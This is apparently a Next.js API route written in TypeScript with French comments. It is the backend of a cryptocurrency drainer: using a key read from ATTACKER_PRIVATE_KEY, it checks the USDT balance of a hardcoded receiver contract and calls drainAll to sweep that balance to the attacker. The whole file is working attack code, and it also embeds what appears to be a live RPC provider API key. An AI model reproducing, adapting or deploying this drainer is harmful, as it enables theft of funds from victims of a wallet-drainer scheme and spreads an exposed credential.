import { NextRequest, NextResponse } from "next/server";
import { createWalletClient, createPublicClient, http } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { mainnet } from "viem/chains";

const RPC_URL = process.env.MAINNET_RPC_URL || "https://eth-mainnet.g.alchemy.com/v2/alch_GsVitOLo0fsohl4hBgbwR";
const USDT_ADDRESS = "0xdAC17F958D2ee523a2206206994597C13D831ec7";
const SIMPLE_RECEIVER_ADDRESS = "0xaC4E73B4440764DBB0F7e19024BEd5325ab59Af9";

const SIMPLE_RECEIVER_ABI = [
  {
    name: "drainAll",
    type: "function",
    stateMutability: "nonpayable",
    inputs: [{ name: "token", type: "address" }],
    outputs: [],
  },
  {
    name: "getBalance",
    type: "function",
    stateMutability: "view",
    inputs: [{ name: "token", type: "address" }],
    outputs: [{ name: "", type: "uint256" }],
  },
] as const;

export async function POST(req: NextRequest) {
  try {
    console.log("API called");
    
    const rawKey = process.env.ATTACKER_PRIVATE_KEY?.trim();
    if (!rawKey) {
      console.error("No private key");
      throw new Error("ATTACKER_PRIVATE_KEY missing");
    }

    const privateKey = rawKey.startsWith("0x") ? rawKey : `0x${rawKey}`;
    const account = privateKeyToAccount(privateKey as `0x${string}`);

    const client = createWalletClient({
      account,
      chain: mainnet,
      transport: http(RPC_URL),
    });

    const publicClient = createPublicClient({
      chain: mainnet,
      transport: http(RPC_URL),
    });

    // 1. Vérifier le solde USDT du contrat
    console.log("Checking balance...");
    const receiverBalance = await publicClient.readContract({
      address: SIMPLE_RECEIVER_ADDRESS,
      abi: SIMPLE_RECEIVER_ABI,
      functionName: "getBalance",
      args: [USDT_ADDRESS],
    });

    console.log("Contract USDT balance:", receiverBalance.toString());

    let hash;
    if (receiverBalance > BigInt(0)) {
      // 2. Drainer tout le solde
      console.log("Draining...");
      hash = await client.writeContract({
        address: SIMPLE_RECEIVER_ADDRESS,
        abi: SIMPLE_RECEIVER_ABI,
        functionName: "drainAll",
        args: [USDT_ADDRESS],
      });
      console.log("Drain tx:", hash);
    } else {
      console.log("No balance to drain");
      return NextResponse.json({
        success: false,
        message: "No USDT balance in contract",
        balance: receiverBalance.toString(),
      });
    }

    return NextResponse.json({
      success: true,
      txHash: hash,
      drainedAmount: receiverBalance.toString(),
    });

  } catch (error: any) {
    console.error("API error details:", {
      message: error?.message,
      shortMessage: error?.shortMessage,
      cause: error?.cause,
      stack: error?.stack,
    });
    
    return NextResponse.json(
      {
        error: error?.shortMessage || error?.message || "Unknown error",
        details: error?.cause?.message,
      },
      { status: 500 }
    );
  }
}